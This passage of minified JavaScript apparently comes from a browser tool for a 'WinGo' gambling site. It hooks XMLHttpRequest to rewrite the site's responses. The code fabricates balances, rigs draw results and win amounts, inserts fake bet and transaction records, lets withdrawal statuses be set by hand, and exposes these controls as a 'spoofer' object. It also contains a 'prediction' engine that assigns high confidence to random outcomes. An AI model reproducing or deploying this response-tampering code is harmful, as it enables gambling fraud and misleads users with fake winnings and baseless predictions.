        (n.data.totalPage = Math.max(1, Math.ceil(U.length / v))),
        (n.data.pageNo = p));
    }
  },
  WinGoBet: function (n, c) {
    if (!c || !c._kBody) {
      ((n.code = 0), (n.msg = "Succeed"), (n.msgCode = 0));
      return;
    }
    try {
      var f = JSON.parse(c._kBody),
        p = f.gameCode || Wn(c._kUrl) || "WinGo",
        v = String(f.issueNumber || ""),
        o = p + ":" + v;
      if (!Y.draws[o]) f0(p, v, c0(p, v));
      var t = Y.draws[o],
        l = P(f.amount),
        q = Math.max(1, P(f.betMultiple || 1)),
        Q = Cn(l, q),
        J = parseFloat((Q * 0.02).toFixed(2)),
        O = 0;
      for (var Z in Y.rigs) if (Z.indexOf(o + ":") === 0) O++;
      var U = o + ":" + O,
        w = Vn[o],
        F = w ? w + 5000 : Date.now() + Yc(p) + 5000;
      if (
        ((Y.rigs[U] = {
          key: U,
          issue: v,
          game: p,
          content: f.betContent,
          amount: l,
          betMultiple: q,
          stake: Q,
          fee: J,
          realAmount: parseFloat((Q - J).toFixed(2)),
          orderNo: "KG" + v + O,
          settled: !1,
          win: null,
          time: Date.now(),
          settleAt: F,
        }),
        Y.balance === null)
      )
        Y.balance = h("balanceOffset", 5000);
      ((Y.balance -= Q), fn(), $0());
      try {
        window.dispatchEvent(
          new CustomEvent("kismat:round", {
            detail: {
              type: "round",
              game: p,
              issue: v,
              num: t.num,
              color: t.color,
              ts: Date.now(),
            },
          }),
        );
      } catch (X) {}
    } catch (X) {}
    ((n.code = 0), (n.msg = "Succeed"), (n.msgCode = 0));
  },
  WinGoState: function (n, c) {
    var f = n && n.current ? n : n && n.data && n.data.current ? n.data : null;
    if (!f || !f.current) return;
    var p = String(f.gameCode || Wn(c ? c._kUrl : null) || ""),
      v = String(f.current.issueNumber || "");
    if (!v) return;
    var o = !1;
    if (p && v && !Y.draws[q0(p, v)]) (f0(p, v, c0(p, v)), (o = !0));
    var t = P(f.current.endTime || 0);
    if (p && v && t > 0) {
      Vn[p + ":" + v] = t;
      var l = t + 5000,
        q = p + ":" + v + ":";
      for (var Q in Y.rigs)
        if (
          Q.indexOf(q) === 0 &&
          !Y.rigs[Q].settled &&
          Y.rigs[Q].settleAt !== l
        )
          Y.rigs[Q].settleAt = l;
    }
    var J = String((f.next && f.next.issueNumber) || k0(v) || "");
    try {
      window.dispatchEvent(
        new CustomEvent("kismat:issue", {
          detail: {
            type: "issue",
            game: p,
            currentIssue: v,
            nextIssue: J,
            currentStart: P(f.current.startTime || 0),
            currentEnd: P(f.current.endTime || 0),
            ts: Date.now(),
          },
        }),
      );
    } catch (O) {}
    if (o) fn();
  },
  GetHistoryIssuePage: function (n, c) {
    var f = n.data && n.data.list;
    if (!f) return;
    var p = Wn(c ? c._kUrl : null),
      v = !1,
      o = f[0] && f[0].issueNumber != null ? String(f[0].issueNumber) : "";
    for (var t = 0; t < f.length; t++) {
      var l = String(f[t].issueNumber || ""),
        q = p0(l, p),
        Q = Ln(l, p);
      if (!Q && p) {
        var J = !q.length ? c0(p, l) : un(p, l);
        ((Q = f0(p, l, J)), (v = !0));
      }
      if (!Q) continue;
      ((f[t].number = String(Q.num)),
        (f[t].color = Q.color),
        (f[t].premium = String(Q.num)));
      for (var O = 0; O < q.length; O++) if (gn(q[O].rig)) v = !0;
    }
    if (v) fn();
    try {
      window.dispatchEvent(
        new CustomEvent("kismat:gameData", {
          detail: {
            type: "history",
            game: p || "",
            latestIssue: o,
            nextIssue: k0(o),
            list: f,
            ts: Date.now(),
          },
        }),
      );
    } catch (Z) {}
  },
  GetWinLossResult: function (n, c) {
    if (!n.data) return;
    var f = String(Zn(c ? c._kUrl : "", "issueNumber") || "");
    if (!f) return;
    var p = Zn(c ? c._kUrl : "", "gameCode");
    if (!p && c && c._kUrl) {
      var v = c._kUrl.match(/\/WinGo\/([^\/?]+)(?:\/|\.json|\?|$)/);
      if (v) p = decodeURIComponent(v[1]);
    }
    var o = p || wc(f);
    if (!o) return;
    var t = p0(f, o);
    if (!t.length) return;
    var l = 0,
      q = !1,
      Q = !1;
    for (var J = 0; J < t.length; J++) {
      if (gn(t[J].rig)) Q = !0;
      if (((l += t[J].rig.win || 0), t[J].rig.win > 0)) q = !0;
    }
    if (((n.data.status = q), (n.data.winAmount = q ? l : 0), Q)) fn();
  },
  GetRecordPage: function (n, c) {
    var f = n.data,
      p = f && f.list;
    if (!p) return;
    var v = Wn(c ? c._kUrl : null),
      o = parseInt(Zn(c ? c._kUrl : "", "pageNo") || f.pageNo || 1, 10),
      t = parseInt(
        Zn(c ? c._kUrl : "", "pageSize") || f.pageSize || p.length || 10,
        10,
      ),
      l = {},
      q = {};
    for (var Q = 0; Q < p.length; Q++) {
      var J = p[Q],
        O = String(J.issueNumber || "");
      if (!l[O]) l[O] = p0(O, v).slice();
      var Z = l[O],
        U = -1,
        w = -1,
        F = Cn(J.amount || 0, J.betMultiple || 1);
      for (var X = 0; X < Z.length; X++) {
        if (String(Z[X].rig.content || "") !== String(J.betContent || ""))
          continue;
        var z = e0(Z[X].rig.stake, F) ? 3 : 0;
        if (Math.abs(P(J.betTime) - P(Z[X].rig.time)) <= 120000) z += 1;
        if (z > w || (z === w && Z[X].rig.time < Z[U].rig.time))
          ((U = X), (w = z));
      }
      if (U < 0) continue;
      var i = Z.splice(U, 1)[0];
      ((q[i.key] = !0), v1(J, i.rig));
    }
    if (o !== 1 || !v) return;
    var y = p.slice();
    for (var $ in Y.rigs) {
      var E = Y.rigs[$];
      if (E.game !== v || q[$]) continue;
      var W = Cc(E),
        S = Cn(W.amount, W.betMultiple),
        V = !1;
      for (var H = 0; H < y.length; H++) {
        var K = y[H];
        if (
          String(K.issueNumber) !== W.issueNumber ||
          String(K.betContent) !== W.betContent
        )
          continue;
        if (!e0(Cn(K.amount || 0, K.betMultiple || 1), S)) continue;
        if (Math.abs(P(K.betTime) - P(W.betTime)) > 1500) continue;
        V = !0;
        break;
      }
      if (!V) y.push(W);
    }
    if (
      (y.sort(function (_, r) {
        return P(r.betTime) - P(_.betTime);
      }),
      y.length > t)
    )
      y = y.slice(0, t);
    if (
      ((f.list = y),
      typeof f.totalCount === "number" && f.totalCount < y.length)
    )
      f.totalCount = y.length;
    if (typeof f.totalPage === "number")
      f.totalPage = Math.max(1, Math.ceil((f.totalCount || y.length) / t));
  },
  GetTrendStatistics: function (n, c) {
    if (!n.data || !n.data.length) return;
    var f = Wn(c ? c._kUrl : null),
      p = null;
    for (var v in Y.rigs) {
      var o = Y.rigs[v];
      if (!o.settled || (f && o.game !== f)) continue;
      if (!p || o.time > p.time) p = o;
    }
    if (!p) return;
    var t = Ln(p.issue, p.game);
    if (t) {
      for (var l = 0; l < n.data.length; l++)
        if (P(n.data[l].number) === t.num) n.data[l].missingCount = 0;
    }
  },
  GetLoadedSetting: function (n) {
    if (n && n.data)
      ((n.data.needPopupFirstRecharge = !1),
        (n.data.isOpenActivityAward = "0"),
        (n.data.isOpenJackpotReward = "0"),
        (n.data.isTaskState = "0"));
  },
  GetFirstRechargeList: function (n) {
    if (n) n.data = [];
  },
  GetSitePopMsgList: function (n) {
    if (n) n.data = [];
  },
  GetTreasureChestPopupItems: function (n) {
    if (n) n.data = [];
  },
  GetActiveSetting: function (n) {
    if (n && n.data)
      ((n.data.isOpenActivityAward = "0"),
        (n.data.isOpenJackpotReward = "0"),
        (n.data.isTaskState = "0"),
        (n.data.unJackpotCount = 0),
        (n.data.unWeeklyAwardCount = 0),
        (n.data.newbieGiftPackCount = 0));
  },
  GetPayTypeName: function (n) {
    if (n && n.data && Array.isArray(n.data.typelist))
      n.data.typelist = n.data.typelist.filter(function (c) {
        var f = (
          (c.payName || "") +
          " " +
          (c.paySysName || "") +
          " " +
          (c.name || "")
        ).toLowerCase();
        return f.indexOf("arpay") === -1;
      });
  },
  GetRechargeTypes: function (n) {
    if (n && n.code === 0 && n.data && Array.isArray(n.data.rechargetypelist))
      ((n.data.rechargetypelist = n.data.rechargetypelist.filter(function (f) {
        var p = (
          (f.payName || "") +
          " " +
          (f.paySysName || "") +
          " " +
          (f.code || "")
        ).toLowerCase();
        return p.indexOf("arpay") === -1;
      })),
        (window.__wgRTCache = JSON.parse(JSON.stringify(n))));
    else if (
      n &&
      n.code !== 0 &&
      window.__wgRTCache &&
      /frequent|rate.?limit/i.test(n.msg || "")
    ) {
      var c = window.__wgRTCache;
      ((n.code = c.code),
        (n.msg = c.msg),
        (n.msgCode = c.msgCode),
        (n.data = c.data));
    }
  },
  GetTransactions: function (n, c) {
    if (!n.data) return;
    var f = {};
    try {
      f = JSON.parse((c && c._kBody) || "{}");
    } catch (H) {}
    var p = parseInt(f.pageNo || 1, 10),
      v = parseInt(f.pageSize || 10, 10),
      o = f.startDate || "",
      t = f.endDate || "",
      l = f.type,
      q = l === void 0 || l === "" || String(l) === "-1",
      Q = o ? new Date(o + " 00:00:00").getTime() : 0,
      J = t ? new Date(t + " 23:59:59").getTime() : 1 / 0,
      O = [];
    for (var Z in Y.rigs) {
      var U = Y.rigs[Z],
        w = P(U.time);
      if (!w || w < Q || w > J) continue;
      if (!q && String(0) !== String(l)) continue;
      var F = P(U.stake);
      if (!F) F = Cn(U.amount, U.betMultiple);
      O.push({
        orderNum: U.orderNo || "KG" + String(U.issue || "") + ":B",
        amount: F,
        type: 0,
        typeName: "Bet amount reduced",
        typeNameCode: "8000",
        addTime: l0(w),
        remark: "",
        _ts: w,
      });
    }
    if (!O.length) return;
    if (!n.data.list)
      n.data = {
        list: [],
        pageNo: 1,
        totalPage: 0,
        totalCount: 0,
      };
    var X = n.data.list || [],
      z = typeof n.data.totalCount === "number" ? n.data.totalCount : X.length,
      i = {};
    for (var y = 0; y < X.length; y++) i[X[y].orderNum] = !0;
    var $ = [];
    for (var E = 0; E < O.length; E++) if (!i[O[E].orderNum]) $.push(O[E]);
    if (p === 1) {
      var W = $.slice(0);
      for (var S = 0; S < X.length; S++)
        ((X[S]._ts = new Date(X[S].addTime || 0).getTime() || 0), W.push(X[S]));
      W.sort(function (H, K) {
        return (K._ts || 0) - (H._ts || 0);
      });
      for (var V = 0; V < W.length; V++) delete W[V]._ts;
      n.data.list = W.slice(0, v);
    }
    ((n.data.totalCount = z + $.length),
      (n.data.totalPage = Math.max(1, Math.ceil(n.data.totalCount / v))),
      (n.data.pageNo = p));
  },
};
function o0(n) {
  try {
    return new Event(n);
  } catch (f) {}
  try {
    var c = document.createEvent("Event");
    return (c.initEvent(n, !1, !1), c);
  } catch (f) {}
  return null;
}
function t0(n, c, f) {
  setTimeout(function () {
    try {
      Object.defineProperty(n, "readyState", {
        value: 4,
        configurable: !0,
      });
    } catch (t) {
      try {
        n.readyState = 4;
      } catch (l) {}
    }
    try {
      Object.defineProperty(n, "status", {
        value: 200,
        configurable: !0,
      });
    } catch (t) {
      try {
        n.status = 200;
      } catch (l) {}
    }
    try {
      Object.defineProperty(n, "responseText", {
        value: c,
        configurable: !0,
      });
    } catch (t) {
      try {
        n.responseText = c;
      } catch (l) {}
    }
    try {
      Object.defineProperty(n, "response", {
        value: c,
        configurable: !0,
      });
    } catch (t) {
      try {
        n.response = c;
      } catch (l) {}
    }
    try {
      if (typeof n.onreadystatechange === "function") n.onreadystatechange();
    } catch (t) {}
    var p = o0("readystatechange");
    if (p)
      try {
        n.dispatchEvent(p);
      } catch (t) {}
    try {
      if (typeof n.onload === "function") n.onload();
    } catch (t) {}
    var v = o0("load");
    if (v)
      try {
        n.dispatchEvent(v);
      } catch (t) {}
    try {
      if (typeof n.onloadend === "function") n.onloadend();
    } catch (t) {}
    var o = o0("loadend");
    if (o)
      try {
        n.dispatchEvent(o);
      } catch (t) {}
  }, f || 10);
}
var y0 = Object.keys(Hn).sort(function (n, c) {
  return c.length - n.length;
});
function Wc(n) {
  var c = typeof n === "string" ? n : "";
  if (Xc(c)) return "WinGoState";
  for (var f = 0; f < y0.length; f++) if (c.indexOf(y0[f]) !== -1) return y0[f];
  return null;
}
var r0 = {},
  Sc = 1e4;
function s0(n) {
  try {
    var c = JSON.parse(n || "{}");
    return "RT:" + (c.payid || 0);
  } catch (f) {
    return "RT:0";
  }
}
var d0 = {},
  Vc = 60000;
function Lc(n, c) {
  try {
    var f = JSON.parse(c || "{}");
    (delete f.signature, delete f.random, delete f.timestamp);
    var p = Object.keys(f).sort(),
      v = "";
    for (var o = 0; o < p.length; o++) v += p[o] + "=" + f[p[o]] + "&";
    return n + ":" + v;
  } catch (t) {
    return n;
  }
}
var l1 = {
    GetUserInfo: 1,
    GetBalance: 1,
    GetWealthState: 1,
    GetVipUsers: 1,
    GetARGameAndPlatWallets: 1,
    GetTreasureChestPopupItems: 1,
    GetActiveSetting: 1,
    GetHomeSettings: 1,
    GetLoadedSetting: 1,
    GetDailyProfitRank: 1,
    GetPwaDomainList: 1,
    NotifyARGameRecover: 1,
    GetSiteMessageList: 1,
    GetRechargeTypes: 1,
    GetSitePopMsgList: 1,
    GetGameCategoryList: 1,
    GetAllGameList: 1,
    GetBannerList: 1,
    GetSaasAllwallets: 1,
    RecoverSaasBalance: 1,
  },
  Qn = {},
  Dc = 2000,
  Hc = l1;
function Gc(n, c) {
  try {
    var f = JSON.parse(c || "{}");
    return (
      n +
      ":" +
      (f.pageNo || 0) +
      ":" +
      (f.pageSize || 0) +
      ":" +
      (f.payid || 0) +
      ":" +
      (f.gameCode || "")
    );
  } catch (p) {
    return n;
  }
}
function o1() {
  var n = b0();
  (setInterval(function () {
    n = b0();
  }, 5000),
    Dn());
  var c = XMLHttpRequest.prototype.open,
    f = XMLHttpRequest.prototype.send;
  ((XMLHttpRequest.prototype.open = function (p, v) {
    if (!n) return c.apply(this, arguments);
    return ((this._kUrl = v), (this._kEp = Wc(v)), c.apply(this, arguments));
  }),
    (XMLHttpRequest.prototype.send = function (p) {
      if (!n) return f.apply(this, arguments);
      if (this._kEp === "GetRechargeTypes") {
        var v = s0(p),
          o = r0[v];
        if (o && Date.now() - o.ts < Sc) {
          t0(this, o.json, 10);
          return;
        }
      }
      if (this._kEp && Hc[this._kEp]) {
        var t = Gc(this._kEp, p),
          l = Qn[t];
        if (l && Date.now() - l.ts < Dc) {
          ((this._kBody = p), l.xhrs.push(this));
          return;
        }
        ((this._kDedupKey = t),
          (Qn[t] = {
            xhrs: [],
            ts: Date.now(),
          }),
          setTimeout(function () {
            var U = Qn[t];
            if (U) {
              for (var w = 0; w < U.xhrs.length; w++)
                t0(
                  U.xhrs[w],
                  '{"code":-1,"data":null,"msg":"dedup timeout","msgCode":-1}',
                  0,
                );
              delete Qn[t];
            }
          }, 1e4));
      }
      if (this._kEp) {
        let U = function () {
          if (J || q.readyState !== 4) return;
          try {
            var w =
              q.responseText ||
              (typeof q.response === "string" ? q.response : "");
            if (!w) return;
            var F = JSON.parse(w);
            Hn[Q](F, q);
            var X = JSON.stringify(F);
            if (
              (Object.defineProperty(q, "responseText", {
                value: X,
                configurable: !0,
              }),
              Object.defineProperty(q, "response", {
                value: X,
                configurable: !0,
              }),
              (J = !0),
              Q === "GetRechargeTypes" && F.code === 0)
            )
              r0[s0(q._kBody)] = {
                json: X,
                ts: Date.now(),
              };
            var z = Lc(Q, q._kBody);
            if (F.code === 0)
              d0[z] = {
                json: X,
                ts: Date.now(),
              };
            else if (
              l1[Q] &&
              (F.code === 313 ||
                F.msgCode === 313 ||
                /frequent|rate.?limit/i.test(F.msg || ""))
            ) {
              var i = d0[z];
              if (i && Date.now() - i.ts < Vc)
                ((X = i.json),
                  Object.defineProperty(q, "responseText", {
                    value: X,
                    configurable: !0,
                  }),
                  Object.defineProperty(q, "response", {
                    value: X,
                    configurable: !0,
                  }));
            }
            if (q._kDedupKey) {
              var y = Qn[q._kDedupKey];
              if (y) {
                for (var $ = 0; $ < y.xhrs.length; $++) t0(y.xhrs[$], X, 5);
                delete Qn[q._kDedupKey];
              }
            }
          } catch (E) {}
        };
        this._kBody = p;
        var q = this,
          Q = this._kEp,
          J = !1,
          O = q.onreadystatechange,
          Z = q.onload;
        ((q.onreadystatechange = function () {
          if ((U(), typeof O === "function")) return O.apply(this, arguments);
        }),
          (q.onload = function () {
            if ((U(), typeof Z === "function")) return Z.apply(this, arguments);
          }),
          q.addEventListener("readystatechange", U),
          q.addEventListener("load", U));
      }
      return f.apply(this, arguments);
    }),
    (window.__kismatAccuracy = h("accuracy", 70)),
    (window.__kismatRigMap = window.__kismatRigMap || {}),
    (window.__wgSpoofer = {
      getSettings: function () {
        return {
          accuracy: h("accuracy", 70),
          balanceOffset: h("balanceOffset", 5000),
        };
      },
      saveSetting: function (p, v) {
        var o = n1();
        if (
          ((o[p] = v),
          localStorage.setItem("wg_spoof_cfg", JSON.stringify(o)),
          p === "accuracy")
        )
          window.__kismatAccuracy = v;
      },
      resetBalance: function () {
        ((Y.balance = null),
          (Y.balance = h("balanceOffset", 5000)),
          fn(),
          $0());
      },
      getWithdrawals: function () {
        return Y.withdrawals;
      },
      updateWithdrawalStatus: function (p, v) {
        if (Y.withdrawals[p]) ((Y.withdrawals[p].state = v), fn());
      },
      predictNum: un,
      rigHash: f1,
      colors: i0,
      isVip: function () {
        return n;
      },
    }));
}
function Pc(n) {
  let c = parseInt(n);
  return {
    num: c,
    big: c >= 5,
    color: c === 0 || c === 5 ? "violet" : c % 2 === 0 ? "red" : "green",
  };
}
function z0(n, c) {
  if (n.length < 2)
    return {
      len: 0,
      val: null,
    };
  let f = n[0][c],
    p = 1;
  for (let v = 1; v < n.length; v++)
    if (n[v][c] === f) p++;
    else break;
  return {
    len: p,
    val: f,
  };
}
function Kc(n, c, f) {
  let p = {};
  return (
    n.slice(0, f).forEach((v) => {
      p[v[c]] = (p[v[c]] || 0) + 1;
    }),
    p
  );
}
function y1(n) {
  if (n.len >= 3)
    return {
      side: !n.val,
      conf: Math.min(0.15 + n.len * 0.08, 0.45),
    };
  if (n.len >= 2)
    return {
      side: !n.val,
      conf: 0.1,
    };
  return {
    side: null,
    conf: 0,
  };
}
function i1(n, c = 10) {
  let f = Kc(n, "big", c),
    p = f[!0] || 0,
    v = f[!1] || 0,
    o = p + v;
  if (o < 5)
    return {
      side: null,
      conf: 0,
    };
  let t = p / o;
  if (t >= 0.7)
    return {
      side: !1,
      conf: 0.12,
    };
  if (t <= 0.3)
    return {
      side: !0,
      conf: 0.12,
    };
  return {
    side: null,
    conf: 0,
  };
}
function q1(n, c = 12) {
  let f = Math.min(c, n.length);
  if (f < 4)
    return {
      side: null,
      conf: 0,
    };
  let p = 0,
    v = 0;
  for (let t = 0; t < f; t++) {
    let l = f - t;
    ((p += (n[t].big ? 1 : -1) * l), (v += l));
  }
  let o = v ? p / v : 0;
  if (Math.abs(o) < 0.08)
    return {
      side: null,
      conf: 0,
    };
  return {
    side: o > 0,
    conf: Math.min(Math.abs(o) * 0.22, 0.18),
  };
}
function $1(n, c = 24) {
  if (n.length < 6)
    return {
      side: null,
      conf: 0,
    };
  let f = n[0].big,
    p = 0,
    v = 0,
    o = Math.min(c, n.length - 1);
  for (let q = 0; q < o; q++) {
    let Q = n[q + 1],
      J = n[q];
    if (Q.big !== f) continue;
    if (J.big === f) p++;
    else v++;
  }
  let t = p + v;
  if (t < 3)
    return {
      side: null,
      conf: 0,
    };
  let l = p / t;
  if (l >= 0.67)
    return {
      side: f,
      conf: Math.min((l - 0.5) * 0.45, 0.18),
    };
  if (l <= 0.33)
    return {
      side: !f,
      conf: Math.min((0.5 - l) * 0.45, 0.18),
    };
  return {
    side: null,
    conf: 0,
  };
}
function z1(n, c = 6) {
  let f = n.slice(0, c);
  if (f.length < 4)
    return {
      side: null,
      conf: 0,
    };
  let p = f.reduce((v, o) => v + o.num, 0) / f.length;
  if (p >= 6.1)
    return {
      side: !0,
      conf: 0.08,
    };
  if (p <= 3.9)
    return {
      side: !1,
      conf: 0.08,
    };
  return {
    side: null,
    conf: 0,
  };
}
function E1(n) {
  if (n.length < 4)
    return {
      detected: !1,
      conf: 0,
    };
  let c = 0,
    f = Math.min(6, n.length - 1);
  for (let p = 0; p < f; p++) if (n[p].big !== n[p + 1].big) c++;
  if (c / f >= 0.8)
    return {
      detected: !0,
      nextSide: !n[0].big,
      conf: 0.15,
    };
  return {
    detected: !1,
    conf: 0,
  };
}
function Nc(n) {
  let c = E1(n);
  return c.detected
    ? {
        side: c.nextSide,
        conf: c.conf,
      }
    : {
        side: null,
        conf: 0,
      };
}
function Bc(n) {
  let c = z0(n, "color");
  if (c.len >= 4 && c.val !== "violet")
    return {
      color: c.val === "red" ? "green" : "red",
      conf: 0.1,
    };
  return {
    color: null,
    conf: 0,
  };
}
function t1(n, c = 2, f = 28) {
  if (n.length < c + 4)
    return {
      side: null,
      conf: 0,
    };
  let p = n
      .slice(0, c)
      .map((Q) => (Q.big ? 1 : 0))
      .join(""),
    v = 0,
    o = 0,
    t = 0,
    l = Math.min(f, n.length - c - 1);
  for (let Q = 1; Q <= l; Q++) {
    if (
      n
        .slice(Q, Q + c)
        .map((U) => (U.big ? 1 : 0))
        .join("") !== p
    )
      continue;
    let O = n[Q - 1].big,
      Z = l - Q + 1;
    ((v += (O ? 1 : -1) * Z), (o += Z), t++);
  }
  if (t < 2 || !o)
    return {
      side: null,
      conf: 0,
    };
  let q = v / o;
  if (Math.abs(q) < 0.12)
    return {
      side: null,
      conf: 0,
    };
  return {
    side: q > 0,
    conf: Math.min(Math.abs(q) * 0.32, 0.24),
  };
}
function Ac(n, c = 20) {
  let f = {};
  n.slice(0, c).forEach((v) => {
    f[v.num] = (f[v.num] || 0) + 1;
  });
  let p = Object.entries(f).sort((v, o) => o[1] - v[1]);
  return {
    hot: p.slice(0, 3).map((v) => parseInt(v[0])),
    cold: p.slice(-3).map((v) => parseInt(v[0])),
  };
}
function Tc(n) {
  let c = [],
    f = 0,
    p = q1(n);
  if (p.conf > 0)
    ((f += p.side ? p.conf : -p.conf),
      c.push({
        name: "momentum",
        type: "trend",
        weight: p.conf,
      }));
  let v = $1(n);
  if (v.conf > 0)
    ((f += v.side ? v.conf : -v.conf),
      c.push({
        name: "transition",
        type: "flow",
        weight: v.conf,
      }));
  let o = z0(n, "big"),
    t = y1(o);
  if (t.conf > 0)
    ((f += t.side ? t.conf : -t.conf),
      c.push({
        name: o.val ? "Big" : "Small",
        type: "streak",
        len: o.len,
        weight: t.conf,
      }));
  let l = i1(n);
  if (l.conf > 0)
    ((f += l.side ? l.conf : -l.conf),
      c.push({
        name: "frequency",
        type: "bias",
        weight: l.conf,
      }));
  let q = z1(n);
  if (q.conf > 0)
    ((f += q.side ? q.conf : -q.conf),
      c.push({
        name: "pressure",
        type: "numbers",
        weight: q.conf,
      }));
  let Q = E1(n);
  if (Q.detected)
    ((f += Q.nextSide ? Q.conf : -Q.conf),
      c.push({
        name: "alternating",
        type: "pattern",
        weight: Q.conf,
      }));
  return {
    bigScore: f,
    signals: c,
    streak: o,
  };
}
function Rc(n, c, f = 24) {
  let p = 0,
    v = 0,
    o = 0,
    t = Math.min(f, c.length - 4);
  for (let l = 1; l <= t; l++) {
    let q = n(c.slice(l));
    if (!q || q.side == null || !q.conf) continue;
    let Q = c[l - 1].big,
      J = t - l + 1;
    ((p += (q.side === Q ? 1 : -1) * q.conf * J), (v += q.conf * J), o++);
  }
  return {
    edge: v ? p / v : 0,
    count: o,
  };
}
var Ic = [
  {
    name: "memory-2",
    type: "memory",
    run: (n) => t1(n, 2, 28),
    minCount: 3,
  },
  {
    name: "memory-3",
    type: "memory",
    run: (n) => t1(n, 3, 36),
    minCount: 2,
  },
  {
    name: "momentum",
    type: "trend",
    run: q1,
    minCount: 4,
  },
  {
    name: "transition",
    type: "flow",
    run: $1,
    minCount: 4,
  },
  {
    name: "revert",
    type: "streak",
    run: (n) => y1(z0(n, "big")),
    minCount: 4,
  },
  {
    name: "hot-cold",
    type: "bias",
    run: i1,
    minCount: 4,
  },
  {
    name: "pressure",
    type: "numbers",
    run: z1,
    minCount: 4,
  },
  {
    name: "alternating",
    type: "pattern",
    run: Nc,
    minCount: 3,
  },
];
function Gn(n) {
  if (!n || n.length < 3)
    return {
      prediction: "Big",
      confidence: 54,
      color: "green",
      signals: [],
      heatmap: {
        hot: [],
        cold: [],
      },
      topNumber: 7,
    };
  let c = n.map((w) => Pc(w.number || w.num || w)),
    f = Ac(c),
    p = Bc(c),
    v = Tc(c),
    o = [],
    t = 0,
    l = 0;
  for (let w of Ic) {
    let F = w.run(c);
    if (!F || F.side == null || !F.conf) continue;
    let X = Rc(w.run, c, 24);
    if (X.count < w.minCount) continue;
    let z = F.side,
      i = Math.min(Math.abs(X.edge), 0.45) * (0.7 + F.conf);
    if (X.edge < -0.18) ((z = !z), (i *= 0.6));
    else if (X.edge < 0.05) continue;
    ((t += (z ? 1 : -1) * i),
      (l += i),
      o.push({
        name: w.name,
        type: w.type,
        weight: Number(i.toFixed(3)),
        edge: Number(X.edge.toFixed(3)),
        mode: z === F.side ? "direct" : "flip",
      }));
  }
  let q = l ? t : v.bigScore,
    Q = q >= 0,
    J = Math.round(
      Math.min(
        Math.max(
          l ? 0.53 + Math.abs(q) * 0.62 + Math.min(l, 0.18) : 0.5 + Math.abs(q),
          0.54,
        ),
        0.92,
      ) * 100,
    ),
    O = p.color ?? (Q ? "red" : "green"),
    Z = f.hot.find((w) => (Q ? w >= 5 : w < 5)) ?? (Q ? 7 : 3),
    U = (o.length ? o : v.signals)
      .sort((w, F) => (F.weight || 0) - (w.weight || 0))
      .slice(0, 4);
  return {
    prediction: Q ? "Big" : "Small",
    confidence: J,
    color: O,
    signals: U,
    heatmap: f,
    topNumber: Z,
    streak: {
      side: v.streak.val ? "Big" : "Small",
      len: v.streak.len,
    },
  };
}
var xc = [
    "053d2b99",
    "49176bf8",
    "62fbe730",
    "31762cc1",
    "ba9fa4ff",
    "46891538",
    "9319baa4",
    "4e868eee",
    "832f9a99",
    "9cf62e12",
  ],
  E0 = Object.create(null),
  I = Xn(),
  Q1 = Z1(I),
  Pn = null,
  mn = null,
  bn = null;
function jc() {
  let n = {};
  for (let c of document.styleSheets) {
    let f;
    try {
      f = c.cssRules;
    } catch (p) {
      continue;
    }
    for (let p of f || []) {
      let v = (p.cssText || "").match(
        /[^"'()\s]*ball_(\d)-[\w-]+\.(?:png|webp)/,
      );
      if (v && !n[v[1]])
        n[v[1]] = v[0].startsWith("/images/")
          ? v[0]
          : "/assets/png/" + v[0].split("/").pop();
    }
  }
  return n;
}
function Mn(n) {
  if (!bn || !bn[n]) bn = jc();
  return bn[n] || "/assets/png/ball_" + n + "-" + xc[n] + ".webp";
}
function a(n = I) {
  if (((n = n || "WinGo_30S"), !E0[n]))
    E0[n] = {
      history: [],
      issue: "",
      latestIssue: "",
      lastSec: -1,
    };
  return E0[n];
}
function gc(n) {
  if (
    ((n = String(n || "")
      .toLowerCase()
      .replace(/\s+/g, "")),
    n.includes("wingo30"))
  )
    return "WinGo_30S";
  if (n.includes("wingo1min") || n.includes("wingo1m")) return "WinGo_1M";
  if (n.includes("wingo3min") || n.includes("wingo3m")) return "WinGo_3M";
  if (n.includes("wingo5min") || n.includes("wingo5m")) return "WinGo_5M";
  return "";
}
function Xn() {
  let n = document.querySelector(
      ".timer-card.active .card-title, .TimeLeft__C-name",
    ),
    c = gc(n && n.textContent);
  if (c) return c;
  let f = (location.hash || "").match(/gameCode=(WinGo_\w+)/);
  return f ? f[1] : "WinGo_30S";
}
function Z1(n) {
  if (!n) return 30;
  let c = n.match(/(\d+)M$/i);
  if (c) return parseInt(c[1], 10) * 60;
  let f = n.match(/(\d+)S$/i);
  if (f) return parseInt(f[1], 10);
  return 30;
}
function d(n) {
  let c = String(n == null ? "" : n).trim();
  return /^\d{8,22}$/.test(c) ? c : "";
}
function Q0(n) {
  if (((n = d(n)), !n)) return "";
  try {
    return (BigInt(n) + 1n).toString();
  } catch (c) {
    return "";
  }
}
function J1(n, c) {
  if (((n = d(n)), (c = d(c)), !n || !c)) return 0;
  try {
    let f = BigInt(n),
      p = BigInt(c);
    return f > p ? 1 : f < p ? -1 : 0;
  } catch (f) {
    return n > c ? 1 : n < c ? -1 : 0;
  }
}
function Kn() {
  let n = Xn();
  if (n && n !== I) X0(n);
}
function M1(n) {
  return ((n = n || I || "WinGo_30S"), (I = n), (Q1 = Z1(n)), a(n), n);
}
function Z0() {
  return document.querySelector("prediction-panel")?.shadowRoot;
}
function Nn() {
  return !!Z0()?.querySelector(".view-pro.active");
}
function hn() {
  return I;
}
function J0() {
  return a().history;
}
function X1() {
  return a().issue;
}
function Y1() {
  return a().latestIssue;
}
function F1(n) {
  a().lastSec = n;
}
function M0(n) {
  if (!n) return "—";
  return n
    .replace(/^WinGo_/, "")
    .replace(/(\d+)S$/i, "$1sec")
    .replace(/(\d+)M$/i, "$1m");
}
function qn(n) {
  let c = Z0();
  if (!c) return;
  let f = c.querySelector("#pro-waiting"),
    p = c.querySelector("#pro-prediction"),
    v = c.querySelector("#pro-card"),
    o = c.querySelector("#scan-lbl");
  if (!f || !p || !v) return;
  if (n === "result") {
    ((f.style.display = "none"),
      (p.style.display = "block"),
      v.classList.remove("shimmer"));
    return;
  }
  if (
    ((f.style.display = "flex"),
    (p.style.display = "none"),
    (v.className = v.className.replace(/\bc-\w+\b/g, "").trim() + " shimmer"),
    o && o.childNodes[0])
  )
    o.childNodes[0].textContent = n === "analyzing" ? "Analyzing" : "Scanning";
}
function O1(n, c) {
  if (!Array.isArray(c) || !c.length) return;
  n = n || Xn() || I;
  let f = d(c[0].issueNumber ?? c[0].issue);
  if (!f) return;
  let p = a(n);
  ((p.history = c), (p.latestIssue = f));
  let v = Q0(f);
  if (v && (!p.issue || J1(p.issue, f) <= 0)) p.issue = v;
  if (n !== I || !Nn()) return;
